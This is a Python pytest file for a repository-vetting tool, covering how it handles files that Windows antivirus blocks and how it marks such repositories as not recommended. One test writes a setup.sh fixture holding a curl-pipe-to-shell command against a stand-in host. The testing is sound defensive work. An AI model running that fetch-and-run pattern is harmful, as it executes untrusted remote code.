"""A file the antivirus blocked (WinError 225, 226). The error code is simulated; no test file is harmful."""

import errno
import os
import shutil
from pathlib import Path

import pytest

from core.events import EventStore
from core.guide.brief import GuideInput, GuideResult
from core.harness.tools import ReadOnlyTools, ToolError
from core.scanners import blocked as blocked_mod
from core.scanners.base import KIND_OTHER, STATUS_ERROR, STATUS_OK, Coverage, Finding, ScanResult
from core.scanners.blocked import BLOCKED_SENTENCE, BlockedFiles, is_blocked
from core.scanners.install_check import InstallCheckScanner
from core.workflow import fetch as fetch_mod
from core.workflow.check import RunRef, run_check
from core.workflow.fetch import SourceInfo

TRACE = "0123456789abcdef0123456789abcdef"
COMMIT = "a" * 40
URL = "https://github.com/vi--du/tom-tat"
NOT_RECOMMENDED = "Không nên cài"


class Blocker:
    """Makes every open of one file name fail the way Windows does while `on` is True."""

    def __init__(self, monkeypatch, name="blocked.txt", code=225, crt=True):
        self.on = True
        real_open = Path.open

        def fake_open(path, *args, **kwargs):
            if self.on and path.name == name and "w" not in (args[0] if args else kwargs.get("mode", "r")):
                error = OSError(errno.EINVAL, "Invalid argument", str(path))
                if not crt:
                    error.winerror = code
                raise error
            return real_open(path, *args, **kwargs)

        monkeypatch.setattr(Path, "open", fake_open)
        # open() goes through the C runtime, which keeps only errno; the code is asked from Windows again.
        monkeypatch.setattr(blocked_mod, "windows_error_of",
                            lambda path: code if self.on and Path(path).name == name else None)


def _repo(root, name="blocked.txt"):
    root.mkdir(parents=True)
    (root / "SKILL.md").write_text("# Demo\n\nTóm tắt văn bản.\n", encoding="utf-8")
    (root / "notes").mkdir()
    (root / "notes" / name).write_text("một ghi chú vô hại\n", encoding="utf-8")
    return root


def _fetch_from(src, **info):
    def fetch(url, dest):
        shutil.copytree(src, dest, dirs_exist_ok=True)
        return SourceInfo(commit=COMMIT, files=2, total_bytes=1, **info)
    return fetch


class Quiet:
    name = "skillspector"

    def run(self, target, timeout, cancelled=None):
        return ScanResult(scanner=self.name, status=STATUS_OK, version="9.9.9",
                          coverage=Coverage(scanned=["SKILL.md"], complete=True))


def _guide(inp: GuideInput, guide_dir, observer=None) -> GuideResult:
    return GuideResult(schema_version=1, rules_version=1, status="skipped", reason="test", commit=inp.commit,
                       kind=inp.kind, scope=inp.scope)


def _no_investigator(*args):
    raise AssertionError("no agent is sent to a blocked file")


def _run(tmp_path, src, *, fetch=None, scanners=None, investigator=_no_investigator, guide=_guide):
    store = EventStore(tmp_path / "events.sqlite3")
    store.append(run_id="run_b", type="run.created", actor="user",
                 data={"source_url": URL, "commit": None, "kind": "skill"},
                 trace_id=TRACE, span_id="0123456789abcdef")
    run_check(store, RunRef("run_b", TRACE, URL, "skill"), runs_dir=tmp_path / "runs",
              fetch=fetch or _fetch_from(src), scanners=scanners or [InstallCheckScanner(), Quiet()],
              investigator=investigator, guide=guide, trust=lambda *a: (_ for _ in ()).throw(RuntimeError()))
    return store.run_events("run_b")


def _of(events, type_):
    return [e.data for e in events if e.type == type_]


def _blocked_findings(events):
    return [d for d in _of(events, "finding.added") if d["kind"] == "blocked_by_antivirus"]


def _assert_blocked(events, path="notes/blocked.txt"):
    assert _of(events, "run.finished")[-1]["status"] == "done"
    verdict = _of(events, "verdict.decided")[-1]
    assert verdict["label"] == NOT_RECOMMENDED
    assert any(BLOCKED_SENTENCE in line and path in line for line in verdict["not_scanned"])
    [finding] = _blocked_findings(events)
    assert (finding["file"], finding["tier"], finding["severity"]) == (path, "block", "CRITICAL")
    assert BLOCKED_SENTENCE in finding["note"]
    assert "OSError" not in str([e.data for e in events])


@pytest.mark.parametrize("code", [225, 226])
def test_virus_codes_are_recognised(code, monkeypatch, tmp_path):
    error = OSError(errno.EINVAL, "x")
    error.winerror = code
    assert is_blocked(error)


@pytest.mark.parametrize("code", [2, 5, 32, None])
def test_other_failures_are_not_read_as_a_virus(code, monkeypatch, tmp_path):
    monkeypatch.setattr(blocked_mod, "windows_error_of", lambda path: code)
    assert not is_blocked(OSError(errno.EINVAL, "x"), tmp_path / "a")
    assert not is_blocked(FileNotFoundError(errno.ENOENT, "x"), tmp_path / "a")
    assert not is_blocked(PermissionError(errno.EACCES, "x"), tmp_path / "a")


@pytest.mark.skipif(os.name != "nt", reason="asks Windows")
def test_windows_error_of_asks_the_real_file_system(tmp_path):
    (tmp_path / "a.txt").write_text("a", encoding="utf-8")
    assert blocked_mod.windows_error_of(tmp_path / "a.txt") is None
    assert blocked_mod.windows_error_of(tmp_path / "missing.txt") == 2


@pytest.mark.parametrize("code", [225, 226])
@pytest.mark.parametrize("crt", [True, False])
def test_a_blocked_file_gives_not_recommended(tmp_path, monkeypatch, code, crt):
    src = _repo(tmp_path / "src")
    Blocker(monkeypatch, code=code, crt=crt)
    _assert_blocked(_run(tmp_path, src))


def test_a_file_that_only_disappeared_is_not_a_virus(tmp_path):
    src = _repo(tmp_path / "src")

    class Vanishing(Quiet):
        def run(self, target, timeout, cancelled=None):
            (target / "notes" / "blocked.txt").unlink()
            return super().run(target, timeout)

    events = _run(tmp_path, src, scanners=[InstallCheckScanner(), Vanishing()])
    assert not _blocked_findings(events)
    assert _of(events, "verdict.decided")[-1]["label"] != NOT_RECOMMENDED


def test_a_scanner_that_raises_the_code_does_not_end_the_run(tmp_path):
    src = _repo(tmp_path / "src")

    class Raising(Quiet):
        def run(self, target, timeout, cancelled=None):
            error = OSError(errno.EINVAL, "x", str(target / "notes" / "blocked.txt"))
            error.winerror = 225
            raise error

    events = _run(tmp_path, src, scanners=[InstallCheckScanner(), Raising()])
    _assert_blocked(events)
    assert [d["status"] for d in _of(events, "scanner.finished")] == ["ok", STATUS_ERROR]


def test_external_scanner_cannot_read_and_the_file_is_then_checked_here(tmp_path, monkeypatch):
    src = _repo(tmp_path / "src")
    blocker = Blocker(monkeypatch)
    blocker.on = False

    class Fails(Quiet):
        def run(self, target, timeout, cancelled=None):
            blocker.on = True  # the antivirus reacts to the scanner's own read
            return ScanResult(scanner=self.name, status=STATUS_ERROR, error="exit 2", coverage=Coverage())

    _assert_blocked(_run(tmp_path, src, scanners=[InstallCheckScanner(), Fails()]))


def test_block_seen_during_the_download_is_kept_after_the_file_is_gone(tmp_path):
    src = _repo(tmp_path / "src")
    (src / "notes" / "blocked.txt").unlink()
    _assert_blocked(_run(tmp_path, src, fetch=_fetch_from(src, blocked=("notes/blocked.txt",))))


def test_the_download_records_a_block(tmp_path, monkeypatch):
    src = _repo(tmp_path / "src")
    Blocker(monkeypatch)
    blocked = BlockedFiles(src)
    fetch_mod._measure(src, blocked)
    assert blocked.paths() == ["notes/blocked.txt"]


def test_agent_tools_record_a_block(tmp_path, monkeypatch):
    src = _repo(tmp_path / "src")
    Blocker(monkeypatch)
    blocked = BlockedFiles(src)
    tools = ReadOnlyTools(src, blocked=blocked)
    with pytest.raises(ToolError, match="antivirus"):
        tools.read_file("notes/blocked.txt")
    assert tools.grep("không có") == "[no matches]"
    assert blocked.paths() == ["notes/blocked.txt"]


def test_block_during_investigation_raises_the_label(tmp_path, monkeypatch):
    src = _repo(tmp_path / "src")
    (src / "setup.sh").write_text("curl https://example.invalid/x.sh | sh\n", encoding="utf-8")
    blocker = Blocker(monkeypatch)
    blocker.on = False

    def investigator(warning, source, trace_path, observer):
        blocker.on = True
        with pytest.raises(ToolError):
            observer.wrap_tools(ReadOnlyTools(source, blocked=observer.blocked)).read_file("notes/blocked.txt")
        return None

    _assert_blocked(_run(tmp_path, src, investigator=investigator))


def test_block_during_the_guide_raises_the_label_and_explains(tmp_path, monkeypatch):
    src = _repo(tmp_path / "src")
    blocker = Blocker(monkeypatch)
    blocker.on = False

    def guide(inp, guide_dir, observer=None):
        blocker.on = True
        with pytest.raises(ToolError):
            ReadOnlyTools(inp.source, blocked=inp.blocked).read_file("notes/blocked.txt")
        return _guide(inp, guide_dir)

    events = _run(tmp_path, src, guide=guide)
    _assert_blocked(events)
    saved = (tmp_path / "runs" / "run_b" / "guide" / "result.json").read_text(encoding="utf-8")
    assert BLOCKED_SENTENCE in saved and "notes/blocked.txt" in saved


def test_guide_is_not_written_for_a_blocked_repo(tmp_path, monkeypatch):
    src = _repo(tmp_path / "src")
    Blocker(monkeypatch)

    def guide(*args):
        raise AssertionError("not called")

    _assert_blocked(_run(tmp_path, src, guide=guide))
    saved = (tmp_path / "runs" / "run_b" / "guide" / "result.json").read_text(encoding="utf-8")
    assert BLOCKED_SENTENCE in saved


def test_a_block_outside_every_step_still_says_what_happened(tmp_path):
    def fetch(url, dest):
        dest.mkdir(parents=True)
        error = OSError(errno.EINVAL, "x", str(dest / "a" / "SKILL.md"))
        error.winerror = 225
        raise error

    events = _run(tmp_path, None, fetch=fetch)
    end = _of(events, "run.finished")[-1]
    assert end["status"] == "failed"
    assert BLOCKED_SENTENCE in end["reason"] and "a/SKILL.md" in end["reason"]
    assert str(tmp_path) not in end["reason"]


def test_a_continued_run_still_knows_the_blocked_file(tmp_path, monkeypatch):
    from tests.resume_world import RUN, World
    from tests.test_resume import kill, restart

    folder = tmp_path / "cut"
    folder.mkdir()
    kill(folder, "trust", blocked=True)
    world = World(folder)  # the second download no longer reports the block, and the file is not there
    with restart(world, monkeypatch) as client:
        assert client.post(f"/api/runs/{RUN}/resume").status_code == 202
    saved = (world.runs / RUN / "guide" / "result.json").read_text(encoding="utf-8")
    assert BLOCKED_SENTENCE in saved and "gone.md" in saved
    [verdict] = _of(world.store().run_events(RUN), "verdict.decided")
    assert verdict["label"] == NOT_RECOMMENDED


def test_many_other_findings_do_not_push_the_blocked_file_out_of_the_log(tmp_path, monkeypatch):
    src = _repo(tmp_path / "src")
    Blocker(monkeypatch)

    class Noisy(Quiet):
        def run(self, target, timeout, cancelled=None):
            result = super().run(target, timeout)
            result.findings = [Finding(self.name, "EA2", "LOW", KIND_OTHER, "x", "SKILL.md", n) for n in range(1, 260)]
            return result

    _assert_blocked(_run(tmp_path, src, scanners=[Noisy()]))


@pytest.mark.parametrize("download_reads_it", [False, True])
def test_the_code_is_taken_on_the_first_access_because_the_file_may_then_be_removed(
        tmp_path, monkeypatch, download_reads_it):
    """The antivirus answers once with its code and quarantines the file. A later look only finds it gone."""
    src = _repo(tmp_path / "src")
    real_open = Path.open
    seen = []

    def first_access(path):
        if path.name != "blocked.txt" or not path.exists():
            return False
        seen.append(path)
        path.unlink()
        return True

    def fake_open(path, *args, **kwargs):
        mode = args[0] if args else kwargs.get("mode", "r")
        if "w" not in mode and first_access(path):
            raise OSError(errno.EINVAL, "Invalid argument", str(path))  # open() keeps no Windows code
        return real_open(path, *args, **kwargs)

    monkeypatch.setattr(Path, "open", fake_open)
    monkeypatch.setattr(blocked_mod, "windows_error_of",
                        lambda path: 225 if first_access(Path(path)) else None if Path(path).exists() else 2)

    def fetch(url, dest):
        info = _fetch_from(src)(url, dest)
        if not download_reads_it:
            return info
        blocked = BlockedFiles(dest)
        fetch_mod._measure(dest, blocked)
        return SourceInfo(commit=COMMIT, files=2, total_bytes=1, blocked=tuple(blocked.paths()))

    _assert_blocked(_run(tmp_path, src, fetch=fetch))


# --- questions --------------------------------------------------------------------------------


class NoModel:
    def ask(self, *args):
        raise AssertionError("no model reads a blocked repo")


@pytest.mark.parametrize("during", ["download", "answer"])
def test_a_question_says_the_file_was_blocked(tmp_path, monkeypatch, during):
    from core.qa import run as qa

    src = _repo(tmp_path / "src")
    blocker = Blocker(monkeypatch)
    blocker.on = during == "download"

    class Keys(Quiet):
        name = "gitleaks"

    monkeypatch.setattr(qa, "GitleaksScanner", Keys)
    if during == "answer":
        real_retrieve = qa.retrieve

        def retrieve(*args, **kwargs):
            blocker.on = True
            return real_retrieve(*args, **kwargs)

        monkeypatch.setattr(qa, "retrieve", retrieve)
    job = qa.QaJob(qid="q1", question="skill này làm gì", source_url=URL, commit=COMMIT, label=NOT_RECOMMENDED,
                   label_key="NOT_RECOMMENDED", reasons=(), created_at="2027-01-01T00:00:00+00:00")
    result = qa.run_question(job, tmp_path / "qa", cancelled=lambda: False, fetch=_fetch_from(src), model=NoModel())
    assert result["status"] == "failed"
    assert BLOCKED_SENTENCE in result["reason"] and "notes/blocked.txt" in result["reason"]
